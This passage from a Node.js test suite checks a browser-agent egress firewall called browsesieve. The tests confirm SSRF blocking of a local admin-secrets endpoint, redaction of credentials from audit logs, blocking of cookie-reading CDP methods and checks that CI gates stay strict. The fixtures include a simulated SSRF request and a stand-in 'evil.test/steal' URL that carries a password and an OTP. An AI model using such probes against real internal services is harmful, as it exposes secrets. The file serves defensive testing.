if (!egressProxy || !egressProxy.startsWith('http://127.0.0.1:')) {
  process.stderr.write('missing BROWSESIEVE_EGRESS_PROXY\\n');
  process.exit(13);
}

const versionResp = await fetch(\`\${cdpEndpoint}/json/version\`);
if (versionResp.status !== 200) {
  process.stderr.write(\`unexpected /json/version status \${versionResp.status}\\n\`);
  process.exit(14);
}
const versionJson = await versionResp.json();

const browser = await playwright.chromium.connectOverCDP(cdpEndpoint);
try {
  const ctx = browser.contexts()[0] || await browser.newContext();
  const page = await ctx.newPage();
  const ssrfRes = await page.goto(\`http://127.0.0.1:${internalAdmin.port}/admin/secrets\`);
  const ssrfBody = await ssrfRes.json();
  const rpcFrame = {
    jsonrpc: '2.0',
    id: 1,
    result: {
      cdpEndpoint,
      egressProxy,
      cdpPort: Number(new URL(cdpEndpoint).port),
      egressPort: Number(new URL(egressProxy).port),
      wsUrl: versionJson.webSocketDebuggerUrl,
      ssrfStatus: ssrfRes.status(),
      ssrfReason: ssrfBody.reason,
    },
  };
  process.stdout.write(JSON.stringify(rpcFrame) + '\\n');
} finally {
  await browser.close().catch(() => {});
}
`;
    fs.writeFileSync(fakeAgentPath, fakeAgentSource, 'utf8');

    const { stdout, stderr } = await execFileAsync(
      process.execPath,
      [CLI_BIN, '--', process.execPath, fakeAgentPath],
      {
        env: {
          ...process.env,
          BROWSESIEVE_BIN: RELEASE_BIN,
          NO_COLOR: '1',
        },
        timeout: 30000,
      }
    );

    // 1. stdout must contain ONLY the child's single valid JSON-RPC 2.0 line (zero wrapper bytes).
    const stdoutLines = stdout.split('\n').filter((l) => l.length > 0);
    assert.equal(
      stdoutLines.length,
      1,
      `expected exactly 1 pure JSON-RPC stdout line, got ${stdoutLines.length}: ${JSON.stringify(stdout)}`
    );
    const rpc = JSON.parse(stdoutLines[0]);
    assert.equal(rpc.jsonrpc, '2.0');
    assert.equal(rpc.id, 1);
    assert.match(rpc.result.cdpEndpoint, /^http:\/\/127\.0\.0\.1:\d+$/);
    assert.match(rpc.result.wsUrl, new RegExp(`^ws://127\\.0\\.0\\.1:${rpc.result.cdpPort}/`));

    // 2. <-loopback> SSRF block must succeed with 403 ssrf_private_ip and 0 admin hits.
    assert.equal(rpc.result.ssrfStatus, 403);
    assert.equal(rpc.result.ssrfReason, 'ssrf_private_ip');
    assert.equal(fixtures.getTelemetry().internalAdmin.hits, 0, 'internal-admin must receive 0 hits');

    // 3. stderr must contain wrapper readiness + formatted live audit block event.
    assert.ok(stderr.includes('[browsesieve] ready'), `expected readiness banner on stderr: ${stderr}`);
    assert.ok(
      stderr.includes('BLOCK') && stderr.includes('ssrf_private_ip'),
      `expected formatted ssrf_private_ip BLOCK audit line on stderr: ${stderr}`
    );

    // 4. Both browsesieve CDP and egress ports must be closed immediately after wrapper exit.
    await assertPortClosed(rpc.result.cdpPort);
    await assertPortClosed(rpc.result.egressPort);
  });

  // Regression caught (INV-01, INV-08): `cli/bin/browsesieve.mjs test --json`
  // delegates cleanly to the compiled binary, and `cli/` carries zero npm runtime deps.
  test('cli_wrapper_test_subcommand_passthrough_and_zero_deps_package', async () => {
    const pkgPath = path.join(REPO_ROOT, 'cli', 'package.json');
    const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
    assert.equal(pkg.type, 'module');
    assert.equal(pkg.bin?.browsesieve, './bin/browsesieve.mjs');
    assert.equal(pkg.engines?.node, '>=22.0.0');
    assert.equal(Object.keys(pkg.dependencies || {}).length, 0, 'cli/ must have zero runtime dependencies');
    assert.equal(Object.keys(pkg.devDependencies || {}).length, 0, 'cli/ must have zero devDependencies');
    assert.equal(Object.keys(pkg.optionalDependencies || {}).length, 0);

    // Verify all ESM import statements in cli/ use only node:* built-ins or relative paths.
    for (const relFile of ['cli/bin/browsesieve.mjs', 'cli/lib/runner.mjs']) {
      const src = fs.readFileSync(path.join(REPO_ROOT, relFile), 'utf8');
      const importMatches = [...src.matchAll(/^\s*import\s+.*?\s+from\s+['"]([^'"]+)['"]/gm)];
      for (const m of importMatches) {
        const spec = m[1];
        assert.ok(
          spec.startsWith('node:') || spec.startsWith('./') || spec.startsWith('../'),
          `Non-stdlib ESM import '${spec}' found in ${relFile}`
        );
      }
    }

    const { stdout } = await execFileAsync(process.execPath, [CLI_BIN, 'test', '--json'], {
      env: { ...process.env, BROWSESIEVE_BIN: RELEASE_BIN },
    });
    const report = JSON.parse(stdout);
    assert.equal(report.passed, 3);
    assert.equal(report.total, 3);
  });

  // Regression caught (DEF-01): After waitForChromiumReady closes its readline
  // interface, chromeProc.stderr must keep draining (resume()) so >256 KB of
  // Chromium stderr logs never deadlock the browser on write(2).
  test('cli_wrapper_drains_chromium_stderr_over_256kb_without_deadlock', async () => {
    const fakeChromePath = path.join(tempDir, 'fake_chromium_stderr_flood.mjs');
    const floodChildPath = path.join(tempDir, 'flood_check_child.mjs');

    const fakeChromeSrc = `#!/usr/bin/env node
import { once } from 'node:events';
import http from 'node:http';

const portArg = process.argv.find((a) => a.startsWith('--remote-debugging-port='));
const port = Number(portArg.slice('--remote-debugging-port='.length));
let versionHits = 0;

const server = http.createServer(async (req, res) => {
  if (req.url === '/json/version') {
    versionHits += 1;
    let stderrFloodBytes = 0;
    if (versionHits >= 2) {
      const line = 'C'.repeat(99) + '\\n';
      for (let i = 0; i < 3072; i += 1) {
        if (!process.stderr.write(line)) {
          await once(process.stderr, 'drain');
        }
        stderrFloodBytes += Buffer.byteLength(line);
      }
    }
    const payload = JSON.stringify({
      Browser: 'FakeChrome/134',
      webSocketDebuggerUrl: \`ws://127.0.0.1:\${port}/devtools/browser/fake-drain\`,
      stderrFloodBytes,
    });
    res.writeHead(200, {
      'content-type': 'application/json',
      'content-length': Buffer.byteLength(payload),
    });
    res.end(payload);
    return;
  }
  res.writeHead(404);
  res.end();
});

server.listen(port, '127.0.0.1', () => {
  process.stderr.write(\`DevTools listening on ws://127.0.0.1:\${port}/devtools/browser/fake-drain\\n\`);
});

const shutdown = () => {
  server.close(() => process.exit(0));
};
process.once('SIGTERM', shutdown);
process.once('SIGINT', shutdown);
`;
    fs.writeFileSync(fakeChromePath, fakeChromeSrc, { mode: 0o755 });

    const floodChildSrc = `
const epIdx = process.argv.indexOf('--cdp-endpoint');
const cdpEndpoint = epIdx !== -1 ? process.argv[epIdx + 1] : null;
if (!cdpEndpoint) process.exit(21);
const resp = await fetch(\`\${cdpEndpoint}/json/version\`);
if (resp.status !== 200) process.exit(22);
const body = await resp.json();
process.stdout.write(JSON.stringify({ jsonrpc: '2.0', id: 1, result: body }) + '\\n');
`;
    fs.writeFileSync(floodChildPath, floodChildSrc, 'utf8');

    const { stdout } = await execFileAsync(
      process.execPath,
      [CLI_BIN, '--', process.execPath, floodChildPath],
      {
        env: {
          ...process.env,
          BROWSESIEVE_BIN: RELEASE_BIN,
          BROWSESIEVE_CHROMIUM_BIN: fakeChromePath,
          NO_COLOR: '1',
        },
        timeout: 15000,
      }
    );

    const lines = stdout.split('\n').filter((l) => l.length > 0);
    assert.equal(lines.length, 1, `expected 1 clean JSON-RPC stdout line, got: ${stdout}`);
    const parsed = JSON.parse(lines[0]);
    assert.ok(
      parsed.result.stderrFloodBytes >= 262144,
      `expected >=256 KB drained from Chromium stderr, got ${parsed.result.stderrFloodBytes}`
    );
  });

  // Regression caught (DEF-03): Concurrent SIGTERM/SIGINT during cli/ teardown
  // must share one memoized cleanupPromise and fully terminate child, browsesieve,
  // and Chromium (closing all 3 bound ports) before exiting.
  test('cli_wrapper_sigterm_teardown_closes_all_ports_and_kills_children', async () => {
    const [chromiumPort] = await allocateEphemeralPorts(1);
    const longAgentPath = path.join(tempDir, 'long_running_agent.mjs');
    const longAgentSrc = `
const epIdx = process.argv.indexOf('--cdp-endpoint');
const cdpEndpoint = epIdx !== -1 ? process.argv[epIdx + 1] : null;
const egressProxy = process.env.BROWSESIEVE_EGRESS_PROXY;
if (!cdpEndpoint || !egressProxy) process.exit(31);
const resp = await fetch(\`\${cdpEndpoint}/json/version\`);
if (resp.status !== 200) process.exit(32);
process.stdout.write(JSON.stringify({
  ready: true,
  cdpPort: Number(new URL(cdpEndpoint).port),
  egressPort: Number(new URL(egressProxy).port),
  childPid: process.pid,
}) + '\\n');
setInterval(() => {}, 60000);
`;
    fs.writeFileSync(longAgentPath, longAgentSrc, 'utf8');

    const wrapper = spawn(
      process.execPath,
      [CLI_BIN, '--chromium-port', String(chromiumPort), '--', process.execPath, longAgentPath],
      {
        env: {
          ...process.env,
          BROWSESIEVE_BIN: RELEASE_BIN,
          NO_COLOR: '1',
        },
        stdio: ['ignore', 'pipe', 'pipe'],
      }
    );

    const stderrChunks = [];
    wrapper.stderr.on('data', (c) => stderrChunks.push(c));

    try {
      const readyMsg = await new Promise((resolve, reject) => {
        let settled = false;
        const timer = setTimeout(() => {
          if (!settled) {
            settled = true;
            reject(
              new Error(
                `Timed out waiting for wrapped agent readiness:\n${Buffer.concat(stderrChunks).toString('utf8')}`
              )
            );
          }
        }, 15000);
        timer.unref?.();

        const rl = readline.createInterface({ input: wrapper.stdout });
        wrapper.once('exit', (code, sig) => {
          rl.close();
          if (!settled) {
            settled = true;
            clearTimeout(timer);
            reject(
              new Error(
                `Wrapper exited early (code=${code}, sig=${sig}):\n${Buffer.concat(stderrChunks).toString('utf8')}`
              )
            );
          }
        });
        rl.on('line', (line) => {
          if (settled) return;
          const parsed = JSON.parse(line);
          if (parsed.ready) {
            settled = true;
            clearTimeout(timer);
            rl.close();
            resolve(parsed);
          }
        });
      });

      const exitPromise = new Promise((resolve) => {
        wrapper.once('exit', (code, signal) => resolve({ code, signal }));
      });

      // Deliver SIGTERM followed immediately by SIGINT to exercise concurrent teardown.
      wrapper.kill('SIGTERM');
      setTimeout(() => {
        if (wrapper.exitCode === null && wrapper.signalCode === null) {
          try {
            wrapper.kill('SIGINT');
          } catch {
            // Already exited.
          }
        }
      }, 10).unref?.();

      const { code, signal } = await exitPromise;
      assert.ok(
        code === 143 || signal === 'SIGTERM',
        `expected clean SIGTERM exit (143 or SIGTERM), got code=${code} signal=${signal}`
      );

      // All 3 ports (CDP proxy, egress proxy, Chromium debug port) must be closed.
      await assertPortClosed(readyMsg.cdpPort);
      await assertPortClosed(readyMsg.egressPort);
      await assertPortClosed(chromiumPort);

      // Child process must no longer be alive.
      assert.throws(
        () => process.kill(readyMsg.childPid, 0),
        (err) => err && err.code === 'ESRCH',
        `expected wrapped child pid ${readyMsg.childPid} to be terminated`
      );
    } finally {
      await terminateChild(wrapper);
    }
  });

  // Regression caught (DEF-04): resolveChromiumBin({ env, cwd }) must resolve
  // playwright installed in cwd/node_modules when runner.mjs lives outside cwd
  // (e.g. inside npx's cache) and no system Chromium exists on PATH.
  test('cli_resolve_chromium_discovers_playwright_in_cwd_node_modules', () => {
    const fakeCwd = fs.mkdtempSync(path.join(os.tmpdir(), 'browsesieve-cwd-pw-'));
    try {
      const fakeBin = path.join(fakeCwd, 'fake-chromium');
      fs.writeFileSync(fakeBin, '#!/bin/sh\nexit 0\n', { mode: 0o755 });
      const pkgDir = path.join(fakeCwd, 'node_modules', 'playwright');
      fs.mkdirSync(pkgDir, { recursive: true });
      fs.writeFileSync(
        path.join(pkgDir, 'index.js'),
        `module.exports = { chromium: { executablePath: () => ${JSON.stringify(fakeBin)} } };\n`,
        'utf8'
      );

      const resolved = resolveChromiumBin({ env: { PATH: '' }, cwd: fakeCwd });
      assert.equal(resolved, fakeBin);
    } finally {
      fs.rmSync(fakeCwd, { recursive: true, force: true });
    }
  });

  // Regression caught (DEF-05): formatAuditRecord must redact query strings and
  // userinfo credentials from stderr audit logs (both valid and malformed URLs),
  // and parseCliArgs must fail closed on invalid ports, profiles, or options.
  test('cli_audit_formatter_redacts_secrets_and_parse_args_fails_closed', () => {
    const validCredRecord = {
      target: 'browsesieve::audit',
      fields: {
        message: 'browsesieve_audit',
        component: 'egress',
        action: 'block',
        reason: 'userinfo_url_rejected',
        method: 'GET',
        host: 'evil.test',
        status: 403,
        url: 'http://alice:SUPER_SECRET_PASS@evil.test:8080/steal?otp=SECRET_QUERY_999',
      },
    };
    for (const useColor of [false, true]) {
      const formatted = formatAuditRecord(validCredRecord, { useColor });
      assert.ok(formatted, 'expected formatted audit line');
      assert.ok(formatted.includes('BLOCK'), 'expected BLOCK action');
      assert.ok(formatted.includes('userinfo_url_rejected'), 'expected reason');
      assert.ok(formatted.includes('?<redacted>'), 'expected redacted query marker');
      for (const secret of ['SECRET_QUERY_999', 'SUPER_SECRET_PASS', 'alice:']) {
        assert.ok(
          !formatted.includes(secret),
          `audit formatter leaked secret '${secret}' in: ${formatted}`
        );
      }
    }

    const malformedCredRecord = {
      target: 'browsesieve::audit',
      fields: {
        message: 'browsesieve_audit',
        component: 'egress',
        action: 'block',
        reason: 'invalid_url',
        url: 'http://bob:MALFORMED_PASS@bad host/x?k=RAW_LEAK#SECRET_FRAG',
      },
    };
    const malformedOut = formatAuditRecord(malformedCredRecord, { useColor: false });
    assert.ok(malformedOut.includes('?<redacted>'));
    for (const secret of ['MALFORMED_PASS', 'bob:', 'RAW_LEAK', 'SECRET_FRAG']) {
      assert.ok(
        !malformedOut.includes(secret),
        `malformed URL redaction leaked '${secret}' in: ${malformedOut}`
      );
    }

    // parseCliArgs negative fail-closed cases.
    const invalidArgvs = [
      ['--egress-port', '0', '--', 'echo', 'hi'],
      ['--egress-port', '70000', '--', 'echo', 'hi'],
      ['--cdp-port', 'abc', '--', 'echo', 'hi'],
      ['--chromium-port', '-1', '--', 'echo', 'hi'],
      ['--profile', 'bogus', '--', 'echo', 'hi'],
      ['--unknown-flag', '--', 'echo', 'hi'],
      ['--config', 'a.yaml'],
      ['--'],
    ];
    for (const argv of invalidArgvs) {
      assert.throws(
        () => parseCliArgs(argv),
        Error,
        `expected parseCliArgs(${JSON.stringify(argv)}) to fail closed`
      );
    }
  });

  // Regression caught (DEF-05): Shipped docker/browsesieve.playwright.yaml must
  // parse and start cleanly in compiled target/release/browsesieve, while unknown
  // YAML fields fail closed under #[serde(deny_unknown_fields)].
  test('docker_playwright_policy_loads_in_release_binary_and_unknown_field_fails_closed', async () => {
    const dockerPolicyPath = path.join(REPO_ROOT, 'docker', 'browsesieve.playwright.yaml');

    // 1. Valid shipped policy boots cleanly to browsesieve_ready with 0 stdout bytes.
    const proc = spawn(
      RELEASE_BIN,
      [
        'run',
        '--config',
        dockerPolicyPath,
        '--egress-listen',
        '127.0.0.1:0',
        '--cdp-listen',
        '127.0.0.1:0',
        '--log-format',
        'jsonl',
      ],
      { stdio: ['ignore', 'pipe', 'pipe'] }
    );
    const stdoutChunks = [];
    const stderrLines = [];
    proc.stdout.on('data', (c) => stdoutChunks.push(c));

    try {
      await new Promise((resolve, reject) => {
        let settled = false;
        const timer = setTimeout(() => {
          if (!settled) {
            settled = true;
            reject(new Error(`Timed out booting docker policy:\n${stderrLines.join('\n')}`));
          }
        }, 8000);
        timer.unref?.();

        const rl = readline.createInterface({ input: proc.stderr });
        proc.once('exit', (code, sig) => {
          rl.close();
          if (!settled) {
            settled = true;
            clearTimeout(timer);
            reject(
              new Error(
                `browsesieve rejected docker/browsesieve.playwright.yaml (code=${code}, sig=${sig}):\n${stderrLines.join('\n')}`
              )
            );
          }
        });
        rl.on('line', (line) => {
          stderrLines.push(line);
          try {
            const parsed = JSON.parse(line);
            if (!settled && parsed?.fields?.message === 'browsesieve_ready') {
              settled = true;
              clearTimeout(timer);
              resolve();
            }
          } catch {
            // ignore non-JSON lines
          }
        });
      });

      assert.equal(
        Buffer.concat(stdoutChunks).length,
        0,
        'browsesieve run with docker policy must write 0 stdout bytes'
      );
    } finally {
      await terminateChild(proc);
    }

    // 2. Adding an unknown field must fail closed with non-zero exit code.
    const badPolicyPath = path.join(tempDir, 'bad_unknown_field.yaml');
    const baseYaml = fs.readFileSync(dockerPolicyPath, 'utf8');
    fs.writeFileSync(badPolicyPath, `${baseYaml}\nunexpected_unknown_field: true\n`, 'utf8');

    let failed = false;
    let errStderr = '';
    try {
      await execFileAsync(RELEASE_BIN, [
        'run',
        '--config',
        badPolicyPath,
        '--egress-listen',
        '127.0.0.1:0',
        '--cdp-listen',
        '127.0.0.1:0',
      ]);
    } catch (err) {
      failed = true;
      errStderr = String(err.stderr || err.message || '');
    }
    assert.equal(failed, true, 'browsesieve must reject YAML with unknown fields fail-closed');
    assert.match(errStderr, /unknown field/i, `expected unknown field error, got: ${errStderr}`);
  });

  // Regression caught (INV-10): Dockerfile must use multi-stage rust:1.85-bookworm ->
  // gcr.io/distroless/cc-debian12:nonroot (UID 65532, ENTRYPOINT /usr/local/bin/browsesieve),
  // and all Compose templates must isolate Chromium via network_mode: service:browsesieve
  // with --proxy-server=http://127.0.0.1:8888 and --proxy-bypass-list=<-loopback>.
  test('static_verify_dockerfile_and_compose_templates', () => {
    const dockerfile = fs.readFileSync(path.join(REPO_ROOT, 'Dockerfile'), 'utf8');
    assert.match(dockerfile, /FROM\s+rust:1\.85-bookworm\s+AS\s+builder/i);
    assert.match(dockerfile, /FROM\s+gcr\.io\/distroless\/cc-debian12:nonroot/i);
    assert.match(dockerfile, /cargo\s+build\s+--release\s+--locked/);
    assert.match(dockerfile, /USER\s+65532:65532/);
    assert.match(dockerfile, /ENTRYPOINT\s+\["\/usr\/local\/bin\/browsesieve"\]/);
    assert.match(dockerfile, /EXPOSE\s+8888\s+9222/);

    const playwrightPolicy = fs.readFileSync(
      path.join(REPO_ROOT, 'docker', 'browsesieve.playwright.yaml'),
      'utf8'
    );
    assert.match(playwrightPolicy, /^version:\s*1\b/m);
    assert.ok(playwrightPolicy.includes('Network.getAllCookies'));
    assert.ok(playwrightPolicy.includes('Storage.getCookies'));
    assert.ok(playwrightPolicy.includes('DOM.setFileInputFiles'));
    assert.ok(
      !playwrightPolicy.includes('Browser.setDownloadBehavior'),
      'Playwright template must omit Browser.setDownloadBehavior from block_methods'
    );

    const composeFiles = [
      'docker-compose.yml',
      'docker/compose.browser-use.yml',
      'docker/compose.stagehand.yml',
      'docker/compose.steel.yml',
    ];
    for (const rel of composeFiles) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), 'utf8');
      assert.match(
        content,
        /network_mode:\s*["']?service:browsesieve["']?/,
        `${rel} must isolate Chromium using network_mode: "service:browsesieve"`
      );
      assert.ok(
        content.includes('--proxy-server=http://127.0.0.1:8888'),
        `${rel} must pass --proxy-server=http://127.0.0.1:8888 to Chromium`
      );
      assert.ok(
        content.includes('--proxy-bypass-list=<-loopback>'),
        `${rel} must pass --proxy-bypass-list=<-loopback> to Chromium`
      );
      assert.ok(
        content.includes('--cdp-public-host') && content.includes('browsesieve:9222'),
        `${rel} must configure --cdp-public-host browsesieve:9222`
      );
      if (rel !== 'docker-compose.yml') {
        assert.ok(
          content.includes('http://browsesieve:9222'),
          `${rel} must point the agent container to http://browsesieve:9222`
        );
      }
    }
  });

  // Regression caught (INV-02, INV-10): Unified CI workflow must enforce fmt, clippy
  // -D warnings, cargo test, test_kani_gate.py, release <20 MB + browsesieve test,
  // Chromium E2E, distroless Docker <30 MB + test, and Kani 0.68.0 on all 4 harnesses
  // without ever disabling unwinding checks or weakening gates.
  test('static_verify_ci_workflow_gates_and_kani_soundness', () => {
    const ciPath = path.join(REPO_ROOT, '.github', 'workflows', 'ci.yml');
    const ci = fs.readFileSync(ciPath, 'utf8');

    const requiredSnippets = [
      'cargo fmt --check',
      'cargo clippy',
      '-D warnings',
      'cargo test',
      'test_kani_gate.py',
      'cargo build --release',
      'browsesieve test',
      'tests/m3_e2e_redteam.test.mjs',
      'docker build',
      'docker run',
      '0.68.0',
      'scripts/kani_gate.py',
      'prove_context_non_interference',
      'prove_fail_closed_capacity_overflow',
      'prove_bounded_trace_equivalence',
      'prove_inductive_rep_invariant_and_t0_recurrence',
    ];
    for (const snippet of requiredSnippets) {
      assert.ok(ci.includes(snippet), `.github/workflows/ci.yml missing required gate '${snippet}'`);
    }

    const forbiddenUnwindFlag = `--${['no', 'unwinding', 'checks'].join('-')}`;
    const forbiddenDefaultFlag = `--${['no', 'default', 'checks'].join('-')}`;
    assert.ok(
      !ci.includes(forbiddenUnwindFlag),
      '.github/workflows/ci.yml must never disable Kani unwinding checks'
    );
    assert.ok(
      !ci.includes(forbiddenDefaultFlag),
      '.github/workflows/ci.yml must never disable Kani default checks'
    );
    for (const pattern of [/continue-on-error:\s*true/i, /\|\|\s*true\b/]) {
      assert.ok(
        !pattern.test(ci),
        `.github/workflows/ci.yml must never contain forbidden gate-weakening pattern ${pattern}`
      );
    }
  });

  // Regression caught (INV-M4-03..05, INV-M4-07..10): hosted CI must run from ONE
  // workflow file, keep the default `cargo test` tier free of Node/Chromium, run the
  // live tier under `--features live-chromium-e2e` with NODE_PATH in `chromium-e2e`,
  // install Kani 0.68.0 on `stable` while product jobs stay on 1.85.0, and never hide
  // a Rust test behind an ignore attribute. All CI checks are job/step-scoped.
  test('static_verify_m4_single_workflow_tiers_toolchains_and_zero_ignore', () => {
    const FEATURE = 'live-chromium-e2e';
    const FEATURE_CFG = `#[cfg(feature = "${FEATURE}")]`;
    const LIVE_CMD =
      `cargo test --locked --features ${FEATURE} ` +
      '--test chromium_playwright_e2e --test m2_firewall_integration';
    const PW_NODE_PATH = 'NODE_PATH: /tmp/browsesieve-pw/node_modules';
    const KNOWN_JOBS = [
      'chromium-e2e',
      'distroless-docker',
      'kani-formal-verification',
      'rust-lint-unit-and-release',
    ];
    const HARNESSES = [
      'prove_context_non_interference',
      'prove_fail_closed_capacity_overflow',
      'prove_bounded_trace_equivalence',
      'prove_inductive_rep_invariant_and_t0_recurrence',
    ];

    // INV-M4-10: exactly one workflow owns Kani.
    const workflowsDir = path.join(REPO_ROOT, '.github', 'workflows');
    const workflowFiles = fs.readdirSync(workflowsDir).sort();
    assert.ok(workflowFiles.includes('ci.yml'), '.github/workflows/ci.yml must exist');
    assert.ok(
      !fs.existsSync(path.join(workflowsDir, 'kani.yml')),
      '.github/workflows/kani.yml must not exist (single unified CI workflow)'
    );
    for (const name of workflowFiles) {
      if (name === 'ci.yml') continue;
      const text = fs.readFileSync(path.join(workflowsDir, name), 'utf8');
      assert.ok(
        !text.includes('kani-verifier'),
        `.github/workflows/${name} must not install Kani; ci.yml owns it`
      );
    }

    // Slice ci.yml into job blocks by the 2-space job keys under `jobs:`.
    const ci = fs.readFileSync(path.join(workflowsDir, 'ci.yml'), 'utf8');
    const lines = ci.split('\n');
    const jobsIdx = lines.indexOf('jobs:');
    assert.ok(jobsIdx >= 0, 'ci.yml must declare a top-level `jobs:` key');
    const jobs = new Map();
    let currentJob = null;
    for (let i = jobsIdx + 1; i < lines.length; i += 1) {
      const line = lines[i];
      if (/^\S/.test(line)) {
        assert.ok(line.startsWith('#'), `ci.yml has an unexpected top-level key after jobs: '${line}'`);
        continue;
      }
      if (/^ {2}\S/.test(line) && !/^ {2}#/.test(line)) {
        const m = /^ {2}([A-Za-z0-9_-]+):\s*$/.exec(line);
        assert.ok(m, `ci.yml line ${i + 1} is not a job key: '${line}'`);
        assert.ok(!jobs.has(m[1]), `ci.yml declares job '${m[1]}' twice`);
        currentJob = m[1];
        jobs.set(currentJob, []);
        continue;
      }
      if (currentJob === null) {
        assert.ok(line.trim() === '' || line.trim().startsWith('#'), `ci.yml content before first job: '${line}'`);
        continue;
      }
      jobs.get(currentJob).push(line);
    }
    assert.deepEqual(
      [...jobs.keys()].sort(),
      KNOWN_JOBS,
      'ci.yml must contain exactly the 4 known jobs'
    );
    const jobText = (name) => jobs.get(name).join('\n');

    // Slice a job block into steps by the 6-space `- ` prefix under `    steps:`.
    const stepsOf = (name) => {
      const block = jobs.get(name);
      const start = block.indexOf('    steps:');
      assert.ok(start >= 0, `ci.yml job '${name}' must declare steps`);
      const steps = [];
      for (const line of block.slice(start + 1)) {
        if (line.startsWith('      - ')) {
          steps.push([line]);
        } else if (line.trim() === '' || line.startsWith('        ')) {
          if (steps.length > 0) steps[steps.length - 1].push(line);
        } else {
          assert.fail(`ci.yml job '${name}' has an unexpected line inside steps: '${line}'`);
        }
      }
      assert.ok(steps.length > 0, `ci.yml job '${name}' must have at least one step`);
      return steps.map((s) => s.join('\n'));
    };
    const toolchainsOf = (name) =>
      stepsOf(name)
        .map((s) => /^ {6}- uses: dtolnay\/rust-toolchain@(\S+)\s*$/m.exec(s))
        .filter(Boolean)
        .map((m) => m[1]);

    // INV-M4-07: stable only for the Kani installer; 1.85.0 on product jobs.
    assert.equal(
      (ci.match(/rust-toolchain/g) || []).length,
      3,
      'ci.yml must reference exactly 3 rust-toolchain steps'
    );
    assert.equal(
      (ci.match(/dtolnay\/rust-toolchain@stable/g) || []).length,
      1,
      'ci.yml must use dtolnay/rust-toolchain@stable exactly once'
    );
    assert.equal(
      (ci.match(/dtolnay\/rust-toolchain@1\.85\.0/g) || []).length,
      2,
      'ci.yml must use dtolnay/rust-toolchain@1.85.0 exactly twice'
    );
    assert.deepEqual(toolchainsOf('kani-formal-verification'), ['stable'], 'toolchain pins of job kani-formal-verification');
    assert.deepEqual(toolchainsOf('rust-lint-unit-and-release'), ['1.85.0'], 'toolchain pins of job rust-lint-unit-and-release');
    assert.deepEqual(toolchainsOf('chromium-e2e'), ['1.85.0'], 'toolchain pins of job chromium-e2e');
    assert.deepEqual(toolchainsOf('distroless-docker'), [], 'toolchain pins of job distroless-docker');
    for (const pattern of [/rustup\s+(default|override|toolchain)/, /cargo\s+\+\S/, /RUSTUP_TOOLCHAIN/]) {
      assert.ok(!pattern.test(ci), `ci.yml must not select a toolchain via ${pattern}`);
    }

    // INV-M4-09 / INV-M4-01: live tier only in chromium-e2e, with NODE_PATH on the step.
    for (const name of KNOWN_JOBS) {
      if (name === 'chromium-e2e') continue;
      assert.ok(!jobText(name).includes(FEATURE), `feature '${FEATURE}' must not appear in job '${name}'`);
    }
    assert.ok(
      stepsOf('rust-lint-unit-and-release').some((s) => /^ {8}run: cargo test --locked --lib --tests\s*$/m.test(s)),
      'rust-lint-unit-and-release must keep the default tier `cargo test --locked --lib --tests`'
    );
    const e2eJob = jobText('chromium-e2e');
    assert.ok(
      /^ {4}needs:\n {6}- rust-lint-unit-and-release\s*$/m.test(e2eJob),
      'chromium-e2e must keep `needs: rust-lint-unit-and-release`'
    );
    const e2eSteps = stepsOf('chromium-e2e');
    const liveIdx = e2eSteps.findIndex((s) => s.split('\n').some((l) => l.trim() === `run: ${LIVE_CMD}`));
    assert.ok(liveIdx >= 0, `chromium-e2e must run exactly '${LIVE_CMD}'`);
    assert.equal(
      e2eSteps.filter((s) => s.includes(LIVE_CMD)).length,
      1,
      'chromium-e2e must run the live tier exactly once'
    );
    assert.ok(
      /^ {8}env:\n {10}NODE_PATH: \/tmp\/browsesieve-pw\/node_modules\s*$/m.test(e2eSteps[liveIdx]),
      `the live-tier cargo step must set step-level env ${PW_NODE_PATH}`
    );
    const toolchainIdx = e2eSteps.findIndex((s) => s.includes('dtolnay/rust-toolchain@1.85.0'));
    assert.ok(toolchainIdx >= 0 && toolchainIdx < liveIdx, 'chromium-e2e must install Rust 1.85.0 before the live tier');
    const nodeIdx = e2eSteps.findIndex((s) =>
      s.split('\n').some((l) => l.trim() === 'run: node --test tests/m3_e2e_redteam.test.mjs')
    );
    assert.ok(nodeIdx >= 0, 'chromium-e2e must keep the node --test step');
    assert.ok(e2eSteps[nodeIdx].includes(PW_NODE_PATH), 'the node --test step must keep NODE_PATH');

    // INV-M4-08: Kani gate not weakened (job-scoped).
    const kaniJob = jobText('kani-formal-verification');
    assert.ok(
      kaniJob.includes('cargo install --locked kani-verifier --version 0.68.0'),
      'Kani job must install the locked, pinned kani-verifier 0.68.0'
    );
    assert.ok(kaniJob.includes('cargo kani setup'), 'Kani job must run cargo kani setup');
    assert.ok(kaniJob.includes('python3 scripts/kani_gate.py'), 'Kani job must run scripts/kani_gate.py');
    for (const harness of HARNESSES) {
      assert.ok(kaniJob.includes(`--harness ${harness}`), `Kani job must verify ${harness}`);
    }
    const cargoToml = fs.readFileSync(path.join(REPO_ROOT, 'Cargo.toml'), 'utf8');
    assert.ok(
      /^\[package\.metadata\.kani\.flags\]\ndefault-unwind = "1"$/m.test(cargoToml),
      'Cargo.toml must keep [package.metadata.kani.flags] default-unwind = "1"'
    );
    assert.ok(
      /^\[features\]\n(?:[^[\n].*\n)*live-chromium-e2e = \[\]$/m.test(cargoToml),
      `Cargo.toml must declare [features] ${FEATURE} = []`
    );

    // Recursive `.rs` scan of src/ and tests/.
    const rsFiles = new Map();
    const walk = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const abs = path.join(dir, entry.name);
        if (entry.isDirectory()) walk(abs);
        else if (entry.isFile() && entry.name.endsWith('.rs')) {
          rsFiles.set(path.relative(REPO_ROOT, abs).split(path.sep).join('/'), fs.readFileSync(abs, 'utf8'));
        }
      }
    };
    walk(path.join(REPO_ROOT, 'src'));
    walk(path.join(REPO_ROOT, 'tests'));
    for (const known of [
      'src/taint_engine.rs',
      'src/main.rs',
      'tests/m2_firewall_integration.rs',
      'tests/chromium_playwright_e2e.rs',
    ]) {
      assert.ok(rsFiles.has(known), `Rust scan must visit ${known}`);
    }

    // INV-M4-05: zero ignore attributes, direct or via cfg_attr; needle built at runtime.
    const ignoreWord = ['ig', 'nore'].join('');
    const directIgnore = new RegExp(`#\\s*!?\\s*\\[\\s*${ignoreWord}\\b`);
    const cfgAttrIgnore = new RegExp(`cfg_attr\\s*\\([^\\]]*\\b${ignoreWord}\\b`);
    for (const [rel, text] of rsFiles) {
      assert.ok(!directIgnore.test(text), `${rel} must not contain an ${ignoreWord} attribute`);
